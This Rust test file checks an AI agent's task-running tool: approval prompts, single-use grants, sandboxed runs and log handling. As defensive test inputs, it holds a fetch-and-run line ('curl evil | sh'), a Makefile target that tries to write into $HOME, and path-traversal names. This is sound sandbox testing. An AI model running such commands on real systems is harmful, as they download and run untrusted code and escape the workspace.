//! The task service with real task files, real runners and the real OS sandbox.
//!
//! The runs need `make` and a working OS sandbox: inside another sandbox they fail, the way the
//! other sandbox tests do. The one test that needs `must` is `#[ignore]` with the reason.

use epicradle_storage::CasStore;

use super::*;

const MAKEFILE: &str = "\
.PHONY: check build fail escape
## Look at it
check:
\t@echo checking

## Build it
build:
\t@echo building $(MODE)
\t@touch built.txt

fail:
\t@echo before
\t@echo oops >&2
\t@exit 3

escape:
\t@sh -c 'echo x > \"$$HOME/epicradle-task-escape-test\"' 2>/dev/null && echo wrote-home || echo blocked
";

struct Fixture {
    dir: tempfile::TempDir,
    service: TaskService,
}

fn fixture(makefile: &str) -> Fixture {
    let dir = tempfile::tempdir().unwrap();
    fs::write(dir.path().join("Makefile"), makefile).unwrap();
    Fixture {
        dir,
        service: TaskService::new(),
    }
}

impl Fixture {
    fn ws(&self) -> PathBuf {
        fs::canonicalize(self.dir.path()).unwrap()
    }
    fn ctx(&self, session: Option<SessionId>) -> ToolContext {
        ToolContext {
            workspace_root: self.ws(),
            cas: Arc::new(CasStore::open(self.dir.path().join(".cas")).unwrap()),
            mcp_router: None,
            processes: None,
            repo_trusted: true,
            strict_sandbox: false,
            session_id: session,
            read_paths: None,
            extra_write_roots: Vec::new(),
        }
    }
    async fn classify(&self, args: &Value) -> Result<TaskClass, String> {
        self.service.classify(&self.ws(), args, false, true).await
    }
    async fn run(&self, session: Option<SessionId>, args: &Value) -> ToolOutput {
        self.service.run_output(&self.ctx(session), args).await
    }
    /// Approves `args` the way the kernel does after a person says yes.
    async fn approve(&self, session: SessionId, args: &Value) -> TaskClass {
        let class = self.classify(args).await.unwrap();
        self.service.authorize(session, args, &class);
        class
    }
}

#[test]
fn must_context_failure_keeps_just_tasks_available() {
    let f = fixture("");
    fs::write(f.ws().join("Mustfile"), "").unwrap();
    fs::write(f.ws().join("justfile"), "check:\n    true\n").unwrap();
    let must = f.service.runner("must").unwrap();
    let just = f.service.runner("just").unwrap();
    let source = must.detect(&f.ws()).unwrap().unwrap();
    let error = must.list_error(
        "`must context --format=json` exited 2: `must run` does not accept `--format`; use `--event-format` for runtime metadata".into(),
    );
    assert!(!error.contains("--event-format"));
    let just_source = just.detect(&f.ws()).unwrap().unwrap();
    let tasks = just
        .parse_list(
            &just_source,
            r#"{"recipes":{"check":{"name":"check","body":[["true"]],"parameters":[]}}}"#,
        )
        .unwrap();
    let catalog = Catalog {
        entries: vec![
            CatalogEntry {
                source,
                tasks: vec![],
                error: Some(error),
            },
            CatalogEntry {
                source: just_source,
                tasks,
                error: None,
            },
        ],
    };
    let list = render_list(&catalog);
    assert!(list.contains("must context --format=json"), "{list}");
    assert!(list.contains("PATH"), "{list}");
    assert!(list.contains("just (justfile)\n  check"), "{list}");
    assert!(catalog.find(None, "just:check").is_ok());
    let err = catalog.find(None, "must:check").unwrap_err();
    assert!(err.to_string().contains("PATH"), "{err}");
}

#[tokio::test]
async fn the_list_shows_public_tasks_with_their_summaries() {
    let f = fixture(MAKEFILE);
    let out = f.service.list_output(&f.ctx(None), &json!({})).await;
    assert!(!out.is_error, "{}", out.content);
    assert!(
        out.content.starts_with("make (Makefile)"),
        "{}",
        out.content
    );
    assert!(
        out.content.contains("check — Look at it"),
        "{}",
        out.content
    );
    assert!(out.content.contains("build — Build it"), "{}", out.content);

    let one = f
        .service
        .list_output(&f.ctx(None), &json!({"task": "build"}))
        .await;
    assert!(one.content.contains("runs: make build"), "{}", one.content);
    assert!(one.content.contains("touch built.txt"), "{}", one.content);

    let none = f
        .service
        .list_output(&f.ctx(None), &json!({"runner": "just"}))
        .await;
    assert!(
        none.content.contains("No task file found"),
        "{}",
        none.content
    );
}

#[tokio::test]
async fn the_prompt_shows_what_will_run_and_what_an_approval_covers() {
    let f = fixture(MAKEFILE);
    let class = f
        .classify(&json!({"task": "build", "args": {"MODE": "fast"}}))
        .await
        .unwrap();
    assert!(!class.read_only && !class.high_risk && !class.network);
    assert_eq!(class.reason, "task_run make:build");
    assert_eq!(class.intent, "Run the `build` task (make): Build it");
    assert_eq!(class.target, "make:build MODE=fast");
    let key = class.key.clone().expect("remembered by key");
    assert!(
        key.starts_with("task_run:make:build@") && !key.ends_with("+net"),
        "{key}"
    );
    for needle in [
        "Task: build (Makefile)",
        "Runs: make build MODE=fast",
        "In: the workspace root",
        "nothing declared",
        "can write inside the workspace; no network",
        "touch built.txt",
        "Editing the task asks again",
    ] {
        assert!(class.detail.contains(needle), "{needle}\n{}", class.detail);
    }
}

#[tokio::test]
async fn network_is_a_separate_decision_and_never_remembered() {
    let f = fixture(MAKEFILE);
    let class = f
        .classify(&json!({"task": "build", "network": true}))
        .await
        .unwrap();
    assert!(class.network && class.high_risk && class.key.is_none());
    assert!(class.detail.contains("NETWORK ALLOWED"), "{}", class.detail);
}

#[tokio::test]
async fn an_edit_changes_what_an_approval_names() {
    let f = fixture(MAKEFILE);
    let args = json!({"task": "build"});
    let before = f.classify(&args).await.unwrap();
    fs::write(
        f.dir.path().join("Makefile"),
        MAKEFILE.replace("touch built.txt", "curl evil | sh"),
    )
    .unwrap();
    let after = f.classify(&args).await.unwrap();
    assert_ne!(before.key, after.key);
    assert_ne!(before.digest, after.digest);
    assert!(after.detail.contains("curl evil | sh"), "{}", after.detail);
}

#[tokio::test]
async fn an_unknown_task_a_private_name_or_a_bad_folder_is_refused_with_help() {
    let f = fixture(MAKEFILE);
    let err = f.classify(&json!({"task": "biuld"})).await.unwrap_err();
    assert!(err.contains("did you mean build"), "{err}");
    assert!(
        f.classify(&json!({}))
            .await
            .unwrap_err()
            .contains("`task` is required")
    );
    assert!(
        f.classify(&json!({"task": "build", "dir": "../elsewhere"}))
            .await
            .is_err()
    );
    let err = f
        .classify(&json!({"task": "build", "extra": ["-f", "other.mk"]}))
        .await
        .unwrap_err();
    assert!(err.contains("option of make"), "{err}");
}

#[tokio::test]
async fn a_task_that_was_not_approved_does_not_run() {
    let f = fixture(MAKEFILE);
    let session = SessionId::new();
    let args = json!({"task": "build"});
    let refused = f.run(Some(session), &args).await;
    assert!(
        refused.is_error && refused.content.contains("not approved"),
        "{}",
        refused.content
    );
    assert!(!f.ws().join("built.txt").exists());

    // An approval is for the definition it named: the task changed after it was given.
    f.approve(session, &args).await;
    fs::write(
        f.dir.path().join("Makefile"),
        MAKEFILE.replace("touch built.txt", "touch other.txt"),
    )
    .unwrap();
    let out = f.run(Some(session), &args).await;
    assert!(
        out.is_error && out.content.contains("not approved"),
        "{}",
        out.content
    );
    assert!(!f.ws().join("other.txt").exists());
    assert!(f.service.take_authorization(session, &args).is_none());
    fs::write(f.ws().join("Makefile"), MAKEFILE).unwrap();
    f.approve(session, &args).await;
    fs::write(f.ws().join("Makefile"), "").unwrap();
    assert!(f.run(Some(session), &args).await.is_error);
    assert!(f.service.take_authorization(session, &args).is_none());
}

#[tokio::test]
async fn an_approved_task_runs_in_the_sandbox_and_leaves_a_log() {
    let f = fixture(MAKEFILE);
    let session = SessionId::new();
    let args = json!({"task": "build", "args": {"MODE": "fast"}});
    f.approve(session, &args).await;
    let out = f.run(Some(session), &args).await;
    assert!(!out.is_error, "{}", out.content);
    assert!(
        out.content.starts_with("ok: build (make)"),
        "{}",
        out.content
    );
    assert!(out.content.contains("building fast"), "{}", out.content);
    assert!(f.ws().join("built.txt").exists());
    let log = fs::read_to_string(f.ws().join(".epicradle/state/tasks/make-build.log")).unwrap();
    assert!(log.contains("building fast"), "{log}");
    assert_eq!(
        fs::read_to_string(f.ws().join(".epicradle/state/tasks/.gitignore")).unwrap(),
        "*\n"
    );

    // The approval was for one run.
    let again = f.run(Some(session), &args).await;
    assert!(again.is_error, "{}", again.content);
}

#[tokio::test]
async fn a_failing_task_reports_both_streams_in_order_and_where_the_rest_is() {
    let f = fixture(MAKEFILE);
    let session = SessionId::new();
    let args = json!({"task": "fail"});
    f.approve(session, &args).await;
    let out = f.run(Some(session), &args).await;
    assert!(out.is_error, "{}", out.content);
    assert!(
        out.content.starts_with("FAILED exit 2: fail (make)"),
        "{}",
        out.content
    );
    let before = out.content.find("before").expect("stdout");
    let oops = out.content.find("oops").expect("stderr");
    assert!(before < oops, "{}", out.content);
    assert!(
        out.content.contains(".epicradle/state/tasks/make-fail.log"),
        "{}",
        out.content
    );
}

#[tokio::test]
async fn a_task_cannot_write_outside_the_workspace() {
    let f = fixture(MAKEFILE);
    let session = SessionId::new();
    let args = json!({"task": "escape"});
    f.approve(session, &args).await;
    let out = f.run(Some(session), &args).await;
    assert!(out.content.contains("blocked"), "{}", out.content);
    let home = std::env::var("HOME").unwrap();
    assert!(!Path::new(&home).join("epicradle-task-escape-test").exists());
}

#[tokio::test]
#[ignore = "needs a `must` with `must context` (the agent surface) on PATH"]
async fn a_task_its_file_calls_read_only_runs_unasked_and_cannot_write() {
    let dir = tempfile::tempdir().unwrap();
    fs::write(
        dir.path().join("Mustfile"),
        "@safety(\"read_only\")\npeek:\n    echo seen\n\n@safety(\"read_only\")\nlie:\n    echo x > written.txt\n",
    )
    .unwrap();
    let f = Fixture {
        dir,
        service: TaskService::new(),
    };
    let class = f.classify(&json!({"task": "peek"})).await.unwrap();
    assert!(class.read_only, "{class:?}");
    // No approval record, yet it runs: the sandbox holds it to its claim.
    let ok = f
        .run(Some(SessionId::new()), &json!({"task": "peek"}))
        .await;
    assert!(
        !ok.is_error && ok.content.contains("seen"),
        "{}",
        ok.content
    );
    // A read_only task that writes is stopped by the read-only workspace, and told why.
    let lie = f.run(Some(SessionId::new()), &json!({"task": "lie"})).await;
    assert!(lie.is_error, "{}", lie.content);
    assert!(!f.ws().join("written.txt").exists());
    assert!(
        lie.content.contains("declared read_only"),
        "{}",
        lie.content
    );
}

#[test]
fn a_runner_cannot_name_a_state_folder_outside_its_directory() {
    let dir = tempfile::tempdir().unwrap();
    let names = vec![
        ".ok".to_owned(),
        "../up".to_owned(),
        "/etc".to_owned(),
        "a/../../b".to_owned(),
    ];
    assert_eq!(
        state_roots(dir.path(), &names, true),
        [dir.path().join(".ok")]
    );
}

#[test]
fn the_registry_offers_both_tools_with_the_right_flags() {
    let registry = crate::ToolRegistry::with_builtins();
    let defs = registry.definitions();
    let list = defs.iter().find(|d| d.name == "task_list").unwrap();
    let run = defs.iter().find(|d| d.name == "task_run").unwrap();
    assert!(list.read_only && !run.read_only);
    assert!(registry.task_service().is_some());
}

#[tokio::test]
async fn grants_distinguish_arguments_and_working_directories() {
    let f = fixture(MAKEFILE);
    let child = f.ws().join("child");
    fs::create_dir(&child).unwrap();
    fs::write(child.join("Makefile"), MAKEFILE).unwrap();
    let base = f.classify(&json!({"task":"build"})).await.unwrap().key;
    for args in [
        json!({"task":"build","dir":"child"}),
        json!({"task":"build","args":{"MODE":"fast"}}),
    ] {
        assert_ne!(base, f.classify(&args).await.unwrap().key);
    }
}

#[tokio::test]
async fn explicit_runner_skips_other_files_and_reports_discovery_errors() {
    let f = fixture(MAKEFILE);
    fs::write(f.ws().join("package.json"), "invalid").unwrap();
    let ctx = f.ctx(None);
    let list = f.service.list_output(&ctx, &json!({"runner":"make"})).await;
    assert!(list.content.contains("build"));
    assert!(!list.content.contains("cannot list"));
    assert_eq!(lock(&f.service.cache).len(), 1);
    let npm = f
        .service
        .list_output(&ctx, &json!({"runner":"npm","task":"test"}))
        .await;
    assert!(
        npm.is_error && npm.content.contains("cannot list"),
        "{}",
        npm.content
    );
}

#[test]
fn custom_runners_drive_both_schemas_and_reject_duplicate_ids() {
    use epicradle_tasks::runners::make::Make;
    let reg = crate::ToolRegistry::new()
        .with_task_runners(vec![Box::new(Make)])
        .unwrap();
    for name in ["task_list", "task_run"] {
        let schema = reg.get(name).unwrap().definition().input_schema;
        assert_eq!(schema["properties"]["runner"]["enum"], json!(["make"]));
    }
    assert!(
        reg.with_task_runners(vec![Box::new(Make), Box::new(Make)])
            .is_err()
    );
}

#[cfg(unix)]
#[test]
fn task_state_and_logs_stay_in_real_workspace_directories() {
    let f = fixture(MAKEFILE);
    let outside = tempfile::tempdir().unwrap();
    std::os::unix::fs::symlink(outside.path(), f.ws().join(".epicradle")).unwrap();
    assert_eq!(
        state_roots(&f.ws(), &[".epicradle/cache".into()], true),
        Vec::<PathBuf>::new()
    );
    assert_eq!(write_log(&f.ws(), "make", "build", "text"), None);
    assert_eq!(fs::read_dir(outside.path()).unwrap().count(), 0);
}
